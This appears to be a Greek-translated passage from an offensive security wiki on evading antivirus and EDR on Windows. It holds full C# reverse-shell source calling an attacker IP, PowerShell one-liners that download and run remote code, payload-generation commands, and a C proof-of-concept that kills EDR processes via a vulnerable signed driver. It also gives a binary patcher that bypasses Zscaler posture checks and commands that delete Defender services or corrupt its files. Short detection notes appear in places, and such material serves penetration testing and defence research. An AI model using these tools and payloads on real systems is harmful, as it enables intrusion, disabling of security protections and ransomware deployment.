C:\Windows\Microsoft.NET\Framework\v4.0.30319\msbuild.exe payload.xml
```

**Το τρέχον πρόγραμμα προστασίας θα τερματίσει τη διεργασία πολύ γρήγορα.**

Για εργασίες MSBuild που φορτώνονται από προμεταγλωττισμένο DLL .NET αντί να μεταγλωττίζονται ενσωματωμένα, ανατρέξτε στις [προμεταγλωττισμένες εργασίες .NET του MSBuild](../generic-hacking/reverse-shells/windows.md#precompiled-net-tasks).

### <span class="translation-source-anchor" id="compiling-our-own-reverse-shell"></span>Μεταγλώττιση του δικού μας αντίστροφου κελύφους

https://medium.com/@Bank_Security/undetectable-c-c-reverse-shells-fab4c0ec4f15

#### <span class="translation-source-anchor" id="first-c-revershell"></span>Πρώτο αντίστροφο κέλυφος C#

Μεταγλωττίστε το με:

```
c:\windows\Microsoft.NET\Framework\v4.0.30319\csc.exe /t:exe /out:back2.exe C:\Users\Public\Documents\Back1.cs.txt
```

Χρησιμοποιήστε το με:

```
back.exe <ATTACKER_IP> <PORT>
```

```csharp
// From https://gist.githubusercontent.com/BankSecurity/55faad0d0c4259c623147db79b2a83cc/raw/1b6c32ef6322122a98a1912a794b48788edf6bad/Simple_Rev_Shell.cs
using System;
using System.Text;
using System.IO;
using System.Diagnostics;
using System.ComponentModel;
using System.Linq;
using System.Net;
using System.Net.Sockets;


namespace ConnectBack
{
	public class Program
	{
		static StreamWriter streamWriter;

		public static void Main(string[] args)
		{
			using(TcpClient client = new TcpClient(args[0], System.Convert.ToInt32(args[1])))
			{
				using(Stream stream = client.GetStream())
				{
					using(StreamReader rdr = new StreamReader(stream))
					{
						streamWriter = new StreamWriter(stream);

						StringBuilder strInput = new StringBuilder();

						Process p = new Process();
						p.StartInfo.FileName = "cmd.exe";
						p.StartInfo.CreateNoWindow = true;
						p.StartInfo.UseShellExecute = false;
						p.StartInfo.RedirectStandardOutput = true;
						p.StartInfo.RedirectStandardInput = true;
						p.StartInfo.RedirectStandardError = true;
						p.OutputDataReceived += new DataReceivedEventHandler(CmdOutputDataHandler);
						p.Start();
						p.BeginOutputReadLine();

						while(true)
						{
							strInput.Append(rdr.ReadLine());
							//strInput.Append("\n");
							p.StandardInput.WriteLine(strInput);
							strInput.Remove(0, strInput.Length);
						}
					}
				}
			}
		}

		private static void CmdOutputDataHandler(object sendingProcess, DataReceivedEventArgs outLine)
        {
            StringBuilder strOutput = new StringBuilder();

            if (!String.IsNullOrEmpty(outLine.Data))
            {
                try
                {
                    strOutput.Append(outLine.Data);
                    streamWriter.WriteLine(strOutput);
                    streamWriter.Flush();
                }
                catch (Exception err) { }
            }
        }

	}
}
```

### <span class="translation-source-anchor" id="c-using-compiler"></span>Χρήση μεταγλωττιστή C#

```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt.txt REV.shell.txt
```

[REV.txt: https://gist.github.com/BankSecurity/812060a13e57c815abe21ef04857b066](https://gist.github.com/BankSecurity/812060a13e57c815abe21ef04857b066)

[REV.shell: https://gist.github.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639](https://gist.github.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639)

Αυτόματη λήψη και εκτέλεση:

```csharp
64bit:
powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/812060a13e57c815abe21ef04857b066/raw/81cd8d4b15925735ea32dff1ce5967ec42618edc/REV.txt', '.\REV.txt') }" && powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639/raw/4137019e70ab93c1f993ce16ecc7d7d07aa2463f/Rev.Shell', '.\Rev.Shell') }" && C:\Windows\Microsoft.Net\Framework64\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt Rev.Shell

32bit:
powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/812060a13e57c815abe21ef04857b066/raw/81cd8d4b15925735ea32dff1ce5967ec42618edc/REV.txt', '.\REV.txt') }" && powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639/raw/4137019e70ab93c1f993ce16ecc7d7d07aa2463f/Rev.Shell', '.\Rev.Shell') }" && C:\Windows\Microsoft.Net\Framework\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt Rev.Shell
```


{{#ref}}
https://gist.github.com/BankSecurity/469ac5f9944ed1b8c39129dc0037bb8f
{{#endref}}

Λίστα εργαλείων συσκότισης κώδικα C#: [https://github.com/NotPrab/.NET-Obfuscator](https://github.com/NotPrab/.NET-Obfuscator)

### C++

```
sudo apt-get install mingw-w64

i686-w64-mingw32-g++ prometheus.cpp -o prometheus.exe -lws2_32 -s -ffunction-sections -fdata-sections -Wno-write-strings -fno-exceptions -fmerge-all-constants -static-libstdc++ -static-libgcc
```

- [https://github.com/paranoidninja/ScriptDotSh-MalwareDevelopment/blob/master/prometheus.cpp](https://github.com/paranoidninja/ScriptDotSh-MalwareDevelopment/blob/master/prometheus.cpp)
- [https://astr0baby.wordpress.com/2013/10/17/customizing-custom-meterpreter-loader/](https://astr0baby.wordpress.com/2013/10/17/customizing-custom-meterpreter-loader/)
- [https://www.blackhat.com/docs/us-16/materials/us-16-Mittal-AMSI-How-Windows-10-Plans-To-Stop-Script-Based-Attacks-And-How-Well-It-Does-It.pdf](https://www.blackhat.com/docs/us-16/materials/us-16-Mittal-AMSI-How-Windows-10-Plans-To-Stop-Script-Based-Attacks-And-How-Well-It-Does-It.pdf)
- [https://github.com/l0ss/Grouper2](https://github.com/l0ss/Grouper2)
- [http://www.labofapenetrationtester.com/2016/05/practical-use-of-javascript-and-com-for-pentesting.html](http://www.labofapenetrationtester.com/2016/05/practical-use-of-javascript-and-com-for-pentesting.html)
- [http://niiconsulting.com/checkmate/2018/06/bypassing-detection-for-a-reverse-meterpreter-shell/](http://niiconsulting.com/checkmate/2018/06/bypassing-detection-for-a-reverse-meterpreter-shell/)

### <span class="translation-source-anchor" id="using-python-for-build-injectors-example"></span>Χρήση της Python για παράδειγμα δημιουργίας injectors:

- [https://github.com/cocomelonc/peekaboo](https://github.com/cocomelonc/peekaboo)

### <span class="translation-source-anchor" id="other-tools"></span>Άλλα εργαλεία

```bash
# Veil Framework:
https://github.com/Veil-Framework/Veil

# Shellter
https://www.shellterproject.com/download/

# Sharpshooter
# https://github.com/mdsecactivebreach/SharpShooter
# Javascript Payload Stageless:
SharpShooter.py --stageless --dotnetver 4 --payload js --output foo --rawscfile ./raw.txt --sandbox 1=contoso,2,3

# Stageless HTA Payload:
SharpShooter.py --stageless --dotnetver 2 --payload hta --output foo --rawscfile ./raw.txt --sandbox 4 --smuggle --template mcafee

# Staged VBS:
SharpShooter.py --payload vbs --delivery both --output foo --web http://www.foo.bar/shellcode.payload --dns bar.foo --shellcode --scfile ./csharpsc.txt --sandbox 1=contoso --smuggle --template mcafee --dotnetver 4

# Donut:
https://github.com/TheWover/donut

# Vulcan
https://github.com/praetorian-code/vulcan
```

### <span class="translation-source-anchor" id="more"></span>Περισσότερα

- [https://github.com/Seabreg/Xeexe-TopAntivirusEvasion](https://github.com/Seabreg/Xeexe-TopAntivirusEvasion)

## <span class="translation-source-anchor" id="bring-your-own-vulnerable-driver-byovd--killing-avedr-from-kernel-space"></span>Φέρτε το δικό σας ευάλωτο πρόγραμμα οδήγησης (BYOVD) – Εξουδετέρωση AV/EDR από τον χώρο του πυρήνα

Το Storm-2603 χρησιμοποίησε ένα μικρό βοηθητικό πρόγραμμα κονσόλας, γνωστό ως **Antivirus Terminator** , για να απενεργοποιήσει τις προστασίες των τελικών σημείων πριν από την εγκατάσταση ransomware. Το εργαλείο φέρνει το **δικό του ευάλωτο αλλά υπογεγραμμένο πρόγραμμα οδήγησης** και το εκμεταλλεύεται για να εκτελεί προνομιούχες λειτουργίες πυρήνα, τις οποίες δεν μπορούν να αποκλείσουν ούτε οι υπηρεσίες προστασίας από ιούς Protected-Process-Light (PPL).<sup>[[12]](#references)</sup>

Βασικά συμπεράσματα
1. **Υπογεγραμμένο πρόγραμμα οδήγησης**: Το αρχείο που εγγράφεται στον δίσκο είναι το `ServiceMouse.sys`, αλλά το δυαδικό αρχείο είναι το νόμιμα υπογεγραμμένο πρόγραμμα οδήγησης `AToolsKrnl64.sys` της Antiy Labs, από το «System In-Depth Analysis Toolkit». Επειδή το πρόγραμμα οδήγησης φέρει έγκυρη υπογραφή της Microsoft, φορτώνεται ακόμη κι όταν είναι ενεργοποιημένη η επιβολή υπογραφής προγραμμάτων οδήγησης (DSE).
2. **Εγκατάσταση υπηρεσίας**:
   ```powershell
   sc create ServiceMouse type= kernel binPath= "C:\Windows\System32\drivers\ServiceMouse.sys"
   sc start  ServiceMouse
   ```
   Η πρώτη γραμμή καταχωρίζει το πρόγραμμα οδήγησης ως **υπηρεσία πυρήνα** και η δεύτερη την εκκινεί, ώστε το `\\.\ServiceMouse` να είναι προσβάσιμο από τον χώρο χρήστη.
3. **Τα IOCTL που εκθέτει το πρόγραμμα οδήγησης**
   | Κωδικός IOCTL | Δυνατότητα                              |
   |-----------:|-----------------------------------------|
   | `0x99000050` | Τερματισμός οποιασδήποτε διεργασίας μέσω PID (χρησιμοποιείται για τον τερματισμό υπηρεσιών Defender/EDR) |
   | `0x990000D0` | Διαγραφή οποιουδήποτε αρχείου από τον δίσκο |
   | `0x990001D0` | Κατάργηση φόρτωσης του προγράμματος οδήγησης και αφαίρεση της υπηρεσίας |

   Ελάχιστο proof-of-concept σε C:
   ```c
   #include <windows.h>
   
   int main(int argc, char **argv){
       DWORD pid = strtoul(argv[1], NULL, 10);
       HANDLE hDrv = CreateFileA("\\\\.\\ServiceMouse", GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
       DeviceIoControl(hDrv, 0x99000050, &pid, sizeof(pid), NULL, 0, NULL, NULL);
       CloseHandle(hDrv);
       return 0;
   }
   ```
4. **Γιατί λειτουργεί**: Το BYOVD παρακάμπτει πλήρως τις προστασίες του χώρου χρήστη· ο κώδικας που εκτελείται στον πυρήνα μπορεί να ανοίξει *προστατευμένες* διεργασίες, να τις τερματίσει ή να παραποιήσει αντικείμενα του πυρήνα, ανεξάρτητα από τις δυνατότητες PPL/PP, ELAM ή άλλες λειτουργίες ενίσχυσης της ασφάλειας.

Ανίχνευση / Μετριασμός
•  Ενεργοποιήστε τη λίστα αποκλεισμού ευάλωτων προγραμμάτων οδήγησης της Microsoft (`HVCI`, `Smart App Control`), ώστε τα Windows να αρνούνται τη φόρτωση του `AToolsKrnl64.sys`.
•  Παρακολουθείτε τη δημιουργία νέων υπηρεσιών *πυρήνα* και ειδοποιηθείτε όταν φορτώνεται πρόγραμμα οδήγησης από κατάλογο εγγράψιμο από όλους ή όταν δεν περιλαμβάνεται στη λίστα επιτρεπόμενων.
•  Παρακολουθείτε λαβές από τον χώρο χρήστη προς προσαρμοσμένα αντικείμενα συσκευών, ακολουθούμενες από ύποπτες κλήσεις `DeviceIoControl`.

### <span class="translation-source-anchor" id="bypassing-zscaler-client-connector-posture-checks-via-on-disk-binary-patching"></span>Παράκαμψη των ελέγχων κατάστασης συσκευής του Zscaler Client Connector μέσω επιδιόρθωσης δυαδικού αρχείου στον δίσκο

Το **Client Connector** της Zscaler εφαρμόζει τοπικά κανόνες κατάστασης συσκευής και βασίζεται στα Windows RPC για να επικοινωνεί τα αποτελέσματα σε άλλα στοιχεία. Δύο αδύναμες επιλογές σχεδιασμού καθιστούν δυνατή την πλήρη παράκαμψη:

1. Η αξιολόγηση της στάσης ασφαλείας γίνεται **εξ ολοκλήρου στην πλευρά του πελάτη** (στον διακομιστή αποστέλλεται μια δυαδική τιμή).
2. Τα εσωτερικά τελικά σημεία RPC ελέγχουν μόνο ότι το εκτελέσιμο που συνδέεται είναι **υπογεγραμμένο από τη Zscaler** (μέσω του `WinVerifyTrust`).<sup>[[11]](#references)</sup>

Με την **τροποποίηση τεσσάρων υπογεγραμμένων δυαδικών αρχείων στον δίσκο** , μπορούν να εξουδετερωθούν και οι δύο μηχανισμοί:

| Δυαδικό αρχείο | Η αρχική λογική έχει τροποποιηθεί | Αποτέλεσμα |
|--------|------------------------|---------|
| `ZSATrayManager.exe` | `devicePostureCheck() → return 0/1` | Επιστρέφει πάντα `1`, ώστε κάθε έλεγχος να θεωρείται επιτυχής |
| `ZSAService.exe` | Έμμεση κλήση στο `WinVerifyTrust` | Αντικαταστάθηκε με NOP ⇒ κάθε διεργασία (ακόμη και μη υπογεγραμμένη) μπορεί να συνδεθεί στους σωλήνες RPC |
| `ZSATrayHelper.dll` | `verifyZSAServiceFileSignature()` | Αντικαταστάθηκε με `mov eax,1 ; ret` |
| `ZSATunnel.exe` | Έλεγχοι ακεραιότητας στη σήραγγα | Παρακάμπτεται με βραχυκύκλωση |

Απόσπασμα από τον ελάχιστο επιδιορθωτή:

```python
pattern = bytes.fromhex("44 89 AC 24 80 02 00 00")
replacement = bytes.fromhex("C6 84 24 80 02 00 00 01")  # force result = 1

with open("ZSATrayManager.exe", "r+b") as f:
    data = f.read()
    off = data.find(pattern)
    if off == -1:
        print("pattern not found")
    else:
        f.seek(off)
        f.write(replacement)
```

Μετά την αντικατάσταση των αρχικών αρχείων και την επανεκκίνηση της στοίβας υπηρεσιών:

* **Όλοι** οι έλεγχοι στάσης ασφαλείας εμφανίζονται **πράσινοι/επιτυχείς**.
* Μη υπογεγραμμένα ή τροποποιημένα δυαδικά αρχεία μπορούν να ανοίξουν τα τελικά σημεία RPC με επώνυμους σωλήνες (π.χ. `\\RPC Control\\ZSATrayManager_talk_to_me`).
* Ο παραβιασμένος κεντρικός υπολογιστής αποκτά απεριόριστη πρόσβαση στο εσωτερικό δίκτυο που ορίζουν οι πολιτικές της Zscaler.

Αυτή η μελέτη περίπτωσης δείχνει πώς οι αποφάσεις εμπιστοσύνης που λαμβάνονται αποκλειστικά στην πλευρά του πελάτη και οι απλοί έλεγχοι υπογραφής μπορούν να παρακαμφθούν με λίγες τροποποιήσεις byte.

## <span class="translation-source-anchor" id="microsoft-defender-btrsys-trusted-functionality-abuse"></span>Κατάχρηση της έμπιστης λειτουργικότητας του `BTR.sys` του Microsoft Defender

Το πρόγραμμα οδήγησης **Αφαίρεσης κατά την εκκίνηση** του Defender αποτελεί χρήσιμο αντίπαλο παράδειγμα του κλασικού BYOVD. Το `BTR.sys` είναι ένα νόμιμο στοιχείο αποκατάστασης υπογεγραμμένο από τη Microsoft, χωρίς σφάλμα αλλοίωσης μνήμης και χωρίς διεπαφή IOCTL· αφού αποκτήσει πρόσβαση διαχειριστή και `SeLoadDriverPrivilege`, ένας χειριστής μπορεί αντί γι’ αυτό να πλαστογραφήσει την ιδιωτική συναλλαγή αποκατάστασης και να εκτελέσει τις προβλεπόμενες λειτουργίες αρχείων/μητρώου στο Ring-0. Πρόκειται για **μηχανισμό εξουδετέρωσης AV/EDR μετά την παραβίαση, όχι για αρχική πρόσβαση ή κλιμάκωση προνομίων**, και το πρόγραμμα οδήγησης μπορεί να εξαχθεί από τον πόρο `MpEngine.dll` `BOOTTIMETOOL` του ίδιου του στόχου, αντί να εισαχθεί ένα εύκολα αναγνωρίσιμο πρόγραμμα οδήγησης τρίτου μέρους.<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="staging-the-one-shot-driver"></span>Προετοιμασία του προγράμματος οδήγησης μίας χρήσης

Το Defender συνήθως αποθέτει τον πόρο ως αρχείο `[a-z]{8}.sys` με τυχαίο όνομα και καταχωρίζει μια ομώνυμη υπηρεσία πυρήνα. Η `DriverEntry` διαβάζει την τιμή `Args` της υπηρεσίας, ανοίγει το καθορισμένο NTFS ADS, αποκρυπτογραφεί και επικυρώνει τη λίστα ενεργειών, γράφει τα δεδομένα ανατροφοδότησης και, μετά την επιτυχή εκτέλεση, επιστρέφει `0xC0000056` (`STATUS_DELETE_PENDING`), ώστε το πρόγραμμα οδήγησης να αποφορτωθεί και να μη συνεχίσει να παραμένει στη μνήμη. Μια πλαστογραφημένη υπηρεσία έχει τις ακόλουθες χαρακτηριστικές τιμές.<sup>[[36]](#references)[[37]](#references)</sup>

```text
Type         = 1
Start        = 1
ErrorControl = 0
ImagePath    = \??\C:\Windows\System32\drivers\<random>.sys
Group        = Boot Bus Extender
Args         = C:\Windows\System32\drivers\<random>.sys:changelist
```

Η ροή `:changelist` περιέχει ένα blob κρυπτογραφημένο με RC4. Οι αναλυμένες εκδόσεις επαναχρησιμοποιούν ένα σταθερό κλειδί 256 byte, επομένως η κρυπτογράφηση δεν αποτελεί όριο εξουσιοδότησης. Ένα έγκυρο κείμενο απλού κειμένου έχει καθολική κεφαλίδα 24 byte (`Magic=0xFEE1DEAD`, `Version=2`, `PayloadOffset=0x10`, CRC κεφαλίδας και αναγνωριστικό συναλλαγής που προκύπτει από το payload), ακολουθούμενη από μια διαδρομή ανατροφοδότησης UTF-16 με τερματισμό null και οποιονδήποτε αριθμό στοιχείων. Κάθε στοιχείο έχει κεφαλίδα 16 byte (`DataSize`, `Action`, `HeaderCRC`, `DataCRC`) και δεδομένα ειδικά για την ενέργεια, τα οποία καταλήγουν σε **ακριβώς τέσσερα byte NUL**. Κάθε περιοχή κεφαλίδας/δεδομένων ελέγχεται ανεξάρτητα με πολυώνυμο CRC-32 `0xEDB88320`, αρχική κατάσταση `0xFFFFFFFF` και **χωρίς τελικό XOR** (`~CRC32`)· η κατάσταση CRC μηδενίζεται για κάθε περιοχή.<sup>[[36]](#references)[[37]](#references)</sup>

Τα αποδεκτά αναγνωριστικά ενεργειών εκθέτουν τις ακόλουθες πρωτογενείς λειτουργίες του πυρήνα.<sup>[[36]](#references)[[37]](#references)</sup>

| Αναγνωριστικό | Δεδομένα στοιχείου | Αποτέλεσμα |
| --- | --- | --- |
| 1 | `[UTF-16 path]` | Διαγραφή αρχείου, συμπεριλαμβανομένου κλειδωμένου αρχείου |
| 2 | `[UTF-16 path]` | Κατάργηση κενού καταλόγου |
| 3 | `[Flags][source][destination]` | Μετακίνηση αρχείου σε προστατευμένη διαδρομή που επιλέγει ο εισβολέας· κενός προορισμός σημαίνει διαγραφή |
| 4 | `[Flags][key path]` | Αναδρομική διαγραφή κλειδιού μητρώου |
| 5 | `[Flags][key path + "\\" + value]` | Διαγραφή τιμής μητρώου |
| 6 | `[Flags][type][size][key path + "\\" + value][data]` | Δημιουργία/ενημέρωση τιμής μητρώου και δημιουργία διαδρομών κλειδιών που λείπουν |

Για τις ενέργειες 5 και 6, ο διαχωριστής κλειδιού/τιμής στο πρωτόκολλο είναι **δύο διαδοχικές ανάστροφες κάθετοι**· μια διαδρομή σε συμβατική μορφοποίηση δεν θα διαχωριστεί σωστά. Το αρχείο ανατροφοδότησης αντικατοπτρίζει σε μεγάλο βαθμό το αίτημα, αλλά τα πρώτα τέσσερα byte δεδομένων κάθε στοιχείου μετατρέπονται στο αντίστοιχο `NTSTATUS`. Για τις ενέργειες 1 και 2, που δεν έχουν αρχικό πεδίο σημαιών, το BTR μετατοπίζει τη διαδρομή στα τέσσερα δεσμευμένα τελικά byte, ώστε να δημιουργήσει χώρο για αυτήν την κατάσταση.<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="btr_cli-workflow-and-early-boot-window"></span>Ροή εργασιών `BTR_CLI` και παράθυρο πρώιμης εκκίνησης

Το [`BTR_CLI`](https://github.com/Dump-GUY/BTR_CLI) υλοποιεί ολόκληρη την αλυσίδα: εξαγωγή του `BTR.sys` από το τοπικό Defender, δημιουργία του `<random>.sys:changelist` και μιας ροής ανατροφοδότησης, σειριοποίηση/υπολογισμός checksum/κρυπτογράφηση αλυσιδωτών ενεργειών, απευθείας δημιουργία του κλειδιού μητρώου της υπηρεσίας και, στη συνέχεια, κλήση της `NtLoadDriver` για `-trigger now` ή διατήρησή του ως πρόγραμμα οδήγησης εκκίνησης συστήματος για `-trigger boot`. Η απευθείας προετοιμασία του μητρώου αποφεύγει τη συνήθη διαδρομή SCM `CreateServiceW` και, επομένως, **δεν** δημιουργεί το συμβάν εγκατάστασης υπηρεσίας με αναγνωριστικό 7045. Τα τεχνουργήματα που δημιουργούνται κατά την εκκίνηση μπορούν αργότερα να αφαιρεθούν με `BTR_CLI.exe -cleanup <service_name>`.<sup>[[36]](#references)[[37]](#references)</sup>

```powershell
# Runtime: remove protected security-service registrations from Ring 0
BTR_CLI.exe -chain -item "4|HKLM\SYSTEM\CurrentControlSet\Services\WdFilter" -item "4|HKLM\SYSTEM\CurrentControlSet\Services\WinDefend" -trigger now

# Boot: delete a security driver before its user-mode protection stack starts
BTR_CLI.exe -a 1 -s "C:\Windows\System32\drivers\wd\WdFilter.sys" -trigger boot
```

Το `Start=0` δεν είναι κατάλληλο, επειδή το BTR εκτελεί λειτουργίες εισόδου/εξόδου αρχείων από το `DriverEntry` πριν να είναι έτοιμα η στοίβα αποθήκευσης και ο σύνδεσμος `SystemRoot`. Αντίθετα, το `Start=1` μαζί με την ομάδα υψηλής προτεραιότητας `Boot Bus Extender` εκτελείται στη Φάση 1: Το NTFS είναι διαθέσιμο, αλλά πολλά προγράμματα οδήγησης ασφαλείας που εκκινούν με το σύστημα και υπηρεσίες EDR σε λειτουργία χρήστη δεν έχουν αρχικοποιηθεί. Φίλτρα που εκκινούν κατά την εκκίνηση, όπως το `WdFilter`, ενδέχεται να έχουν ήδη φορτωθεί, αλλά το BTR μπορεί να αφαιρέσει τα δυαδικά αρχεία τους ή τη διαμόρφωση υπηρεσίας πριν από την επόμενη εκκίνηση, καθώς και να διαγράψει εκτελέσιμα αρχεία υπηρεσιών πριν τα εκκινήσει το SCM. Το ELAM δεν καλύπτει αυτό το κενό, επειδή το BTR εκτελείται μετά την αξιολόγηση εκκίνησης και φέρει έγκυρη υπογραφή Microsoft.<sup>[[36]](#references)</sup>

Πολλαπλές ενέργειες εκτελούνται σε μία συναλλαγή. Το PoC τοποθετεί πρώτη την Ενέργεια 1 για το σταθερά καθορισμένο `\SystemRoot\Temp\BootClean.log`: το BTR δημιουργεί αυτό το αρχείο καταγραφής και, στη συνέχεια, εκτελεί το δικό του αίτημα διαγραφής και το αφαιρεί πριν από την εκφόρτωσή του. Αυτό μειώνει τα αποδεικτικά στοιχεία, ενώ η τοποθέτηση σχολίων στο `<random>.sys:<random>.dat` επιτρέπει την αφαίρεση του προγράμματος οδήγησης και των δύο ροών μαζί.<sup>[[36]](#references)[[37]](#references)</sup>

### <span class="translation-source-anchor" id="high-signal-detection-correlations"></span>Συσχετίσεις ανίχνευσης υψηλής διακριτικής ικανότητας

Οι κανόνες που βασίζονται μόνο σε υπογραφές και η λίστα αποκλεισμού ευάλωτων προγραμμάτων οδήγησης της Microsoft δεν αντιμετωπίζουν την κατάχρηση της προβλεπόμενης λειτουργικότητας του BTR. Προτιμήστε αυτές τις συσχετίσεις συμπεριφοράς, διακρίνοντας παράλληλα τη νόμιμη προέλευση του Defender από έναν αυθαίρετο εκκινητή.<sup>[[36]](#references)</sup>

- **Sysmon 15:** Η δημιουργία του `.sys:changelist` είναι καθολική για τη σταδιοποίηση BTR. Μια ADS `.dat` προσαρτημένη στο ίδιο `.sys` είναι ιδιαίτερα ύποπτη, επειδή το νόμιμο Defender συνήθως τοποθετεί τα σχόλια στο `C:\ProgramData\Microsoft\Windows Defender\Scans\RebootActions\`.
- **Sysmon 12/13 χωρίς System 7045:** συσχετίστε την άμεση δημιουργία του `HKLM\SYSTEM\CurrentControlSet\Services\<random>` που περιέχει `Args=...:changelist` και `Group=Boot Bus Extender` με την απουσία αντίστοιχου συμβάντος εγκατάστασης SCM.
- **Sysmon 6 -> 23:** συσχετίστε τη φόρτωση γνωστού προγράμματος οδήγησης BTR από προέλευση εκτός Defender με επακόλουθη διαγραφή αρχείου που αποδίδεται στο `System`/PID 4, ιδιαίτερα όταν πρόκειται για δυαδικά αρχεία ασφαλείας.
- **Sysmon 11 -> 23:** ειδοποιηθείτε για την ταχεία δημιουργία και διαγραφή του `\SystemRoot\Temp\BootClean.log` από το `System`/PID 4.
- Περιορίστε και ελέγχετε την εκχώρηση/ενεργοποίηση του `SeLoadDriverPrivilege`· η υπογραφή Microsoft από μόνη της δεν επαρκεί ως ένδειξη εμπιστοσύνης όταν ένα πρόγραμμα οδήγησης εργαλείου ασφαλείας σταδιοποιείται από τα `cmd.exe`, PowerShell ή άγνωστη διεργασία.

## <span class="translation-source-anchor" id="abusing-protected-process-light-ppl-to-tamper-avedr-with-lolbins"></span>Κατάχρηση του Protected Process Light (PPL) για παραποίηση AV/EDR με LOLBINs

Το Protected Process Light (PPL) επιβάλλει μια ιεραρχία υπογραφών/επιπέδων, έτσι ώστε μόνο προστατευμένες διεργασίες ίδιου ή υψηλότερου επιπέδου να μπορούν να παραποιήσουν η μία την άλλη. Από επιθετική σκοπιά, αν μπορείτε να εκκινήσετε νόμιμα ένα δυαδικό αρχείο με δυνατότητα PPL και να ελέγχετε τα ορίσματά του, μπορείτε να μετατρέψετε καλοπροαίρετη λειτουργικότητα (π.χ. καταγραφή) σε έναν περιορισμένο, μηχανισμό εγγραφής με υποστήριξη PPL σε προστατευμένους καταλόγους που χρησιμοποιούνται από AV/EDR.<sup>[[16]](#references)[[17]](#references)[[18]](#references)[[19]](#references)[[20]](#references)</sup>

Τι απαιτείται για να εκτελείται μια διεργασία ως PPL
- Το EXE-στόχος (και κάθε DLL που φορτώνεται) πρέπει να είναι υπογεγραμμένο με EKU συμβατό με PPL.
- Η διεργασία πρέπει να δημιουργηθεί με το CreateProcess χρησιμοποιώντας τις σημαίες: `EXTENDED_STARTUPINFO_PRESENT | CREATE_PROTECTED_PROCESS`.
- Πρέπει να ζητηθεί συμβατό επίπεδο προστασίας που να αντιστοιχεί στον υπογράφοντα του δυαδικού αρχείου (π.χ. `PROTECTION_LEVEL_ANTIMALWARE_LIGHT` για υπογράφοντες κατά του κακόβουλου λογισμικού, `PROTECTION_LEVEL_WINDOWS` για υπογράφοντες Windows). Λανθασμένα επίπεδα θα προκαλέσουν αποτυχία κατά τη δημιουργία.

Δείτε επίσης εδώ μια ευρύτερη εισαγωγή στα PP/PPL και στην προστασία LSASS:

{{#ref}}
stealing-credentials/credentials-protections.md
{{#endref}}

Εργαλεία εκκίνησης
- Βοηθητικό εργαλείο ανοιχτού κώδικα: CreateProcessAsPPL (επιλέγει το επίπεδο προστασίας και προωθεί ορίσματα στο EXE-στόχο):
  - [https://github.com/2x7EQ13/CreateProcessAsPPL](https://github.com/2x7EQ13/CreateProcessAsPPL)<sup>[[19]](#references)</sup>
- Μοτίβο χρήσης:

```text
CreateProcessAsPPL.exe <level 0..4> <path-to-ppl-capable-exe> [args...]
# example: spawn a Windows-signed component at PPL level 1 (Windows)
CreateProcessAsPPL.exe 1 C:\Windows\System32\ClipUp.exe <args>
# example: spawn an anti-malware signed component at level 3
CreateProcessAsPPL.exe 3 <anti-malware-signed-exe> <args>
```

Primitive LOLBIN: ClipUp.exe
- Το υπογεγραμμένο δυαδικό αρχείο συστήματος `C:\Windows\System32\ClipUp.exe` εκκινεί τον εαυτό του και δέχεται μια παράμετρο για την εγγραφή ενός αρχείου καταγραφής σε διαδρομή που καθορίζει ο καλών.
- Όταν εκκινείται ως διεργασία PPL, η εγγραφή του αρχείου γίνεται με την υποστήριξη του PPL.
- Το ClipUp δεν μπορεί να αναλύσει διαδρομές που περιέχουν κενά· χρησιμοποιήστε σύντομες διαδρομές 8.3 για να υποδείξετε συνήθως προστατευμένες θέσεις.

Βοηθητικά εργαλεία για σύντομες διαδρομές 8.3
- Εμφάνιση σύντομων ονομάτων: `dir /x` σε κάθε γονικό κατάλογο.
- Υπολογισμός σύντομης διαδρομής στο cmd: `for %A in ("C:\ProgramData\Microsoft\Windows Defender\Platform") do @echo %~sA`

Αλυσίδα κατάχρησης (αφηρημένη)
1) Εκκινήστε το LOLBIN που υποστηρίζει PPL (ClipUp) με `CREATE_PROTECTED_PROCESS` χρησιμοποιώντας έναν εκκινητή (π.χ. CreateProcessAsPPL).
2) Περάστε το όρισμα διαδρομής αρχείου καταγραφής του ClipUp για να εξαναγκάσετε τη δημιουργία αρχείου σε έναν προστατευμένο κατάλογο AV (π.χ. Defender Platform). Αν χρειάζεται, χρησιμοποιήστε σύντομα ονόματα 8.3.
3) Αν το δυαδικό αρχείο-στόχος είναι συνήθως ανοιχτό/κλειδωμένο από το AV όσο εκτελείται (π.χ. MsMpEng.exe), προγραμματίστε την εγγραφή κατά την εκκίνηση, πριν ξεκινήσει το AV, εγκαθιστώντας μια υπηρεσία αυτόματης εκκίνησης που εκτελείται αξιόπιστα νωρίτερα. Επαληθεύστε τη σειρά εκκίνησης με το Process Monitor (καταγραφή εκκίνησης).
4) Κατά την επανεκκίνηση, η εγγραφή με υποστήριξη PPL γίνεται πριν το AV κλειδώσει τα δυαδικά αρχεία του, καταστρέφοντας το αρχείο-στόχο και εμποδίζοντας την εκκίνηση.

Παράδειγμα εντολής (οι διαδρομές έχουν απαλειφθεί/συντομευτεί για λόγους ασφάλειας):

```text
# Run ClipUp as PPL at Windows signer level (1) and point its log to a protected folder using 8.3 names
CreateProcessAsPPL.exe 1 C:\Windows\System32\ClipUp.exe -ppl C:\PROGRA~3\MICROS~1\WINDOW~1\Platform\<ver>\samplew.dll
```

Σημειώσεις και περιορισμοί
- Δεν μπορείτε να ελέγξετε το περιεχόμενο που γράφει το ClipUp πέρα από τη θέση εγγραφής· αυτό το primitive είναι κατάλληλο για καταστροφή και όχι για ακριβή εισαγωγή περιεχομένου.
